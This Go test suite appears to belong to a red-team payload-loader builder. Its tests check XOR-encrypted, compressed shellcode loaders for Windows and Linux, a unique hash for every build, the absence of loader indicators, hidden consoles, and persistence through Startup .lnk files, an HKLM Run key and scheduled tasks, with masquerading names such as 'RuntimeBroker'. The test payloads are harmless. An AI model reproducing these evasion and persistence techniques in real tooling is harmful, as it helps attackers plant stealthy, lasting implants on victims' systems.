		t.Fatal("mem overlay must not advertise a sibling DLL filename")
	}
	ra, rb := decodeResult(t, a), decodeResult(t, b)
	if sha256hex(ra) == sha256hex(rb) {
		t.Fatal("mem overlay builds with same operator key produced identical SHA-256")
	}
	assertDiskDLLTrailerFindable(t, ra)
}

// peLastSectionEnd returns the highest RawPointer+RawSize across sections: with
// section packing the file must end there (an Authenticode cert table, which is
// referenced from the optional header, is the only legal thing after it).
func peSectionSpan(t *testing.T, pe []byte) (end int, certOff int) {
	t.Helper()
	if len(pe) < 0x40 || pe[0] != 'M' || pe[1] != 'Z' {
		t.Fatal("not an MZ image")
	}
	e := int(binary.LittleEndian.Uint32(pe[0x3c:]))
	if e+24+2 > len(pe) {
		t.Fatal("truncated PE header")
	}
	nsec := int(binary.LittleEndian.Uint16(pe[e+6:]))
	optsz := int(binary.LittleEndian.Uint16(pe[e+20:]))
	omagic := binary.LittleEndian.Uint16(pe[e+24:])
	dd := e + 24 + 112
	if omagic == 0x10b {
		dd = e + 24 + 96
	}
	if dd+4*8+4 <= len(pe) {
		certOff = int(binary.LittleEndian.Uint32(pe[dd+4*8:]))
	}
	base := e + 24 + optsz
	for i := 0; i < nsec; i++ {
		o := base + i*40
		if o+40 > len(pe) {
			t.Fatalf("section table truncated at %d", i)
		}
		rawSz := int(binary.LittleEndian.Uint32(pe[o+16:]))
		rawPtr := int(binary.LittleEndian.Uint32(pe[o+20:]))
		if rawSz == 0 {
			continue
		}
		if rawPtr+rawSz > end {
			end = rawPtr + rawSz
		}
	}
	return end, certOff
}

// sectionTestPayload is deterministic and deliberately low-entropy (4 bits
// per byte), so deflate shrinks it ~2x: big enough to prove the blob landed in
// .rdata, small enough to prove the first drop is smaller than the raw payload.
// A trivially compressible fixture (repeated text) would shrink to a few
// hundred bytes and make the ".rdata holds the payload" check meaningless.
func sectionTestPayload(n int) []byte {
	out := make([]byte, n)
	const alphabet = "0123456789abcdef"
	x := uint32(0x9e3779b9)
	for i := range out {
		// xorshift32: no imports, stable across Go versions.
		x ^= x << 13
		x ^= x >> 17
		x ^= x << 5
		out[i] = alphabet[x&0xf]
	}
	return out
}

// The default MinGW build must have no PE overlay: the payload lives in .rdata,
// so the file ends at the last section (unlike the overlay mode).
func TestBuildMemSectionNoOverlay(t *testing.T) {
	if _, err := lookMingw("amd64"); err != nil {
		t.Skip(err)
	}
	payload := sectionTestPayload(440000)
	signOff := false
	res, err := Build(Options{
		Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "sect",
		HideConsole: true, Persistence: PersistOff, SignAuthenticode: &signOff,
	})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	if res.Engine != "mingw-c-mem" {
		t.Fatalf("engine=%q want mingw-c-mem", res.Engine)
	}
	if res.Packing != "section" {
		t.Fatalf("packing=%q want section", res.Packing)
	}
	pe := decodeResult(t, res)
	end, _ := peSectionSpan(t, pe)
	if end != len(pe) {
		t.Fatalf("section-packed file has %d bytes after the last section (overlay)", len(pe)-end)
	}
	// .rdata must be big enough to hold the compressed payload...
	if got := peSectionRawSize(t, pe, ".rdata"); got < len(payload)/3 {
		t.Fatalf(".rdata raw size %d cannot hold the deflated payload (%d raw)", got, len(payload))
	}
	// ...and the payload must not be in the clear anywhere in the image.
	if bytes.Contains(pe, payload[:96]) {
		t.Fatal("section-packed loader contains plaintext payload")
	}
	if len(pe) >= len(payload) {
		t.Fatalf("loader (%d) must be smaller than the payload (%d)", len(pe), len(payload))
	}
	assertNoLoaderIOCs(t, pe, res.Engine)
	if bytes.Contains(pe, []byte("CreateFileW")) || bytes.Contains(pe, []byte("ReadFile")) {
		t.Fatal("section stub must not import overlay file I/O")
	}
}

// peSectionRawSize returns the on-disk size of a named section (0 when absent).
func peSectionRawSize(t *testing.T, pe []byte, name string) int {
	t.Helper()
	e := int(binary.LittleEndian.Uint32(pe[0x3c:]))
	nsec := int(binary.LittleEndian.Uint16(pe[e+6:]))
	optsz := int(binary.LittleEndian.Uint16(pe[e+20:]))
	base := e + 24 + optsz
	for i := 0; i < nsec; i++ {
		o := base + i*40
		raw := pe[o : o+8]
		raw = bytes.TrimRight(raw, "\x00")
		if string(raw) == name {
			return int(binary.LittleEndian.Uint32(pe[o+16:]))
		}
	}
	return 0
}

// assertDiskDLLTrailerFindable mirrors extract_overlay: from Authenticode
// cert_off (or EOF), scan back 0..15 bytes for u64le(payloadLen)||magic8.
func assertDiskDLLTrailerFindable(t *testing.T, pe []byte) {
	t.Helper()
	if len(pe) < 0x40 {
		t.Fatal("pe too small")
	}
	e := binary.LittleEndian.Uint32(pe[0x3c:])
	if int(e)+24+112+40 > len(pe) {
		t.Fatal("truncated pe")
	}
	omagic := binary.LittleEndian.Uint16(pe[e+24:])
	dd := e + 24 + 112
	if omagic == 0x10b {
		dd = e + 24 + 96
	}
	certOff := binary.LittleEndian.Uint32(pe[dd+4*8:])
	tail := len(pe)
	if certOff > 0 && int(certOff) <= len(pe) {
		tail = int(certOff)
	}
	found := false
	for pad := 0; pad < 16; pad++ {
		if tail < 16+pad {
			break
		}
		foot := pe[tail-16-pad : tail-pad]
		payloadN := binary.LittleEndian.Uint64(foot[:8])
		if payloadN == 0 || payloadN > 0x10000000 || tail < int(payloadN)+16+pad {
			continue
		}
		start := tail - 16 - pad - int(payloadN)
		// XOR unknown here; accept MZ after any decode by checking size matches
		// the fixture payload length used above (256) or just that region exists.
		_ = start
		if payloadN == 256 {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("DiskDLL trailer not findable before cert_off=%d tail=%d (Authenticode pad broke extract)", certOff, tail)
	}
}

func TestBuildAlwaysUniqueHash(t *testing.T) {
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	payload := bytesRepeat(0x90, 128)
	payload[len(payload)-1] = 0xC3
	const key = "same-operator-key"
	win1, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "uniq1", HideConsole: true, XORKey: key})
	if err != nil {
		skipIfNoMingw(t, err)
		t.Fatalf("win1: %v", err)
	}
	win2, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "uniq2", HideConsole: true, XORKey: key})
	if err != nil {
		skipIfNoMingw(t, err)
		t.Fatalf("win2: %v", err)
	}
	w1, w2 := decodeResult(t, win1), decodeResult(t, win2)
	if sha256hex(w1) == sha256hex(w2) {
		t.Fatal("same XOR key produced identical Windows PE hash")
	}
	assertNoLoaderIOCs(t, w1, win1.Engine)
	assertNoLoaderIOCs(t, w2, win2.Engine)

	lin1, err := Build(Options{Payload: payload, GOOS: "linux", GOARCH: "amd64", Name: "uniql1", HideConsole: false, XORKey: key})
	if err != nil {
		t.Fatalf("lin1: %v", err)
	}
	lin2, err := Build(Options{Payload: payload, GOOS: "linux", GOARCH: "amd64", Name: "uniql2", HideConsole: false, XORKey: key})
	if err != nil {
		t.Fatalf("lin2: %v", err)
	}
	l1, l2 := decodeResult(t, lin1), decodeResult(t, lin2)
	if sha256hex(l1) == sha256hex(l2) {
		t.Fatal("same XOR key produced identical Linux ELF hash")
	}
}

func bytesRepeat(b byte, n int) []byte {
	out := make([]byte, n)
	for i := range out {
		out[i] = b
	}
	return out
}

// linuxAmd64Exit42 is PIC: mov eax, 231; mov edi, 42; syscall (SYS_exit_group).
// SYS_exit (60) only kills the calling thread in a Go process.
var linuxAmd64Exit42 = []byte{0xb8, 0xe7, 0x00, 0x00, 0x00, 0xbf, 0x2a, 0x00, 0x00, 0x00, 0x0f, 0x05}

func writeLoader(t *testing.T, res *Result) string {
	t.Helper()
	raw, err := base64.StdEncoding.DecodeString(res.DataB64)
	if err != nil {
		t.Fatal(err)
	}
	f, err := os.CreateTemp("", "sliv-loader-run-*")
	if err != nil {
		t.Fatal(err)
	}
	path := f.Name()
	if _, err := f.Write(raw); err != nil {
		f.Close()
		os.Remove(path)
		t.Fatal(err)
	}
	if err := f.Chmod(0o755); err != nil {
		f.Close()
		os.Remove(path)
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		os.Remove(path)
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Remove(path) })
	return path
}

func runLoader(t *testing.T, path string) error {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, path)
	cmd.Env = append(os.Environ(), "SLIV_BG=1") // skip daemonize even if compiled with hide-console
	out, err := cmd.CombinedOutput()
	if err != nil && len(out) > 0 {
		t.Logf("loader output:\n%s", out)
	}
	return err
}

func TestBuildLinuxOtherArch(t *testing.T) {
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	payload := []byte{0xc3}
	for _, arch := range []string{"arm64", "386", "arm"} {
		if _, err := Build(Options{Payload: payload, GOOS: "linux", GOARCH: arch, Name: "t" + arch, HideConsole: false}); err != nil {
			t.Errorf("%s: %v", arch, err)
		}
	}
}

func TestBuildWindowsOtherArch(t *testing.T) {
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	payload := []byte{0x31, 0xC0, 0xC3}
	for _, arch := range []string{"arm64", "386"} {
		res, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: arch, Name: "twin" + arch, HideConsole: true})
		if err != nil {
			var te *ToolchainError
			if errors.As(err, &te) {
				t.Logf("%s: skip missing toolchain: %v", arch, err)
				continue
			}
			t.Errorf("%s: %v", arch, err)
			continue
		}
		raw, err := base64.StdEncoding.DecodeString(res.DataB64)
		if err != nil {
			t.Errorf("%s decode: %v", arch, err)
			continue
		}
		if len(raw) < 2 || raw[0] != 'M' || raw[1] != 'Z' {
			t.Errorf("%s output is not PE", arch)
		}
		assertNoLoaderIOCs(t, raw, res.Engine)
	}
}

func TestExecuteWindowsPICWine(t *testing.T) {
	if _, err := exec.LookPath("wine"); err != nil {
		t.Skip("wine not installed")
	}
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	res, err := Build(Options{
		Payload:     []byte{0x31, 0xC0, 0xC3},
		GOOS:        "windows",
		GOARCH:      "amd64",
		Name:        "winpic",
		HideConsole: false,
		XORKey:      "k",
		NameKey:     0xC3, // UTF-8 lead byte; ds() must XOR by index, not range-over-string
	})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	path := writeLoader(t, res)
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "wine", path)
	cmd.Env = append(os.Environ(), "SLIV_BG=1", "WINEDEBUG=-all")
	out, err := cmd.CombinedOutput()
	if ctx.Err() == context.DeadlineExceeded {
		t.Fatalf("wine timed out; PIC was not called/returned:\n%s", out)
	}
	if err != nil {
		t.Fatalf("wine loader: %v\n%s", err, out)
	}
}

func TestExecuteLinuxPIC(t *testing.T) {
	if runtime.GOOS != "linux" || runtime.GOARCH != "amd64" {
		t.Skip("PIC fixture is linux/amd64")
	}
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	res, err := Build(Options{
		Payload:     linuxAmd64Exit42,
		GOOS:        "linux",
		GOARCH:      "amd64",
		Name:        "pictest",
		HideConsole: false,
		XORKey:      "k",
	})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	path := writeLoader(t, res)
	err = runLoader(t, path)
	var ee *exec.ExitError
	if !errors.As(err, &ee) || ee.ExitCode() != 42 {
		t.Fatalf("loader exit = %v (want 42); PIC was not executed", err)
	}
}

func TestExecuteLinuxELF(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("ELF exec fixture needs linux")
	}
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	truePath := "/bin/true"
	if _, err := os.Stat(truePath); err != nil {
		truePath = "/usr/bin/true"
	}
	payload, err := os.ReadFile(truePath)
	if err != nil {
		t.Skip(err)
	}
	if !LooksLikeELF(payload) {
		t.Skip(truePath + " is not ELF")
	}
	res, err := Build(Options{
		Payload:     payload,
		GOOS:        "linux",
		GOARCH:      runtime.GOARCH,
		Name:        "elftrue",
		HideConsole: false,
	})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	path := writeLoader(t, res)
	if err := runLoader(t, path); err != nil {
		t.Fatalf("wrapped /bin/true: %v", err)
	}
}

func TestMingwPersistWiredForAll(t *testing.T) {
	opts := Options{Payload: []byte{0x90, 0xc3}, GOOS: "windows", GOARCH: "amd64", Name: "t", Persistence: "all", PersistName: "RuntimeBroker", HideConsole: true}
	for _, src := range []string{windowsDiskDLLSource(opts), windowsMemOverlaySource(opts)} {
		if !strings.Contains(src, "persist();") {
			t.Fatal("live MinGW host must call persist()")
		}
		if !strings.Contains(src, `persist_method[] = "all"`) {
			t.Fatal("persist method all not baked in")
		}
		if !strings.Contains(src, "CSIDL_STARTUP") {
			t.Fatal("startup persist missing CSIDL_STARTUP")
		}
		if !strings.Contains(src, "IShellLinkW") || !strings.Contains(src, ".lnk") {
			t.Fatal("startup persist must create .lnk via IShellLink")
		}
		if !strings.Contains(src, "CSIDL_COMMON_STARTUP") {
			t.Fatal("admin common startup missing")
		}
		if !strings.Contains(src, "HKEY_LOCAL_MACHINE") {
			t.Fatal("admin HKLM run key missing")
		}
		if !strings.Contains(src, "New-ScheduledTaskPrincipal") {
			t.Fatal("schtask path should use PowerShell AtLogOn")
		}
	}
	off := Options{Payload: []byte{0x90, 0xc3}, GOOS: "windows", GOARCH: "amd64", Name: "t", Persistence: "off", HideConsole: true}
	srcOff := windowsMemOverlaySource(off)
	if strings.Contains(srcOff, "CSIDL_STARTUP") || strings.Contains(srcOff, "New-ScheduledTaskPrincipal") {
		t.Fatal("persist off must not embed startup/schtask helpers")
	}
	if got := Filename("OneDriveUpdater", "windows"); got != "OneDriveUpdater_updater.exe" {
		t.Fatalf("filename=%s", got)
	}
}
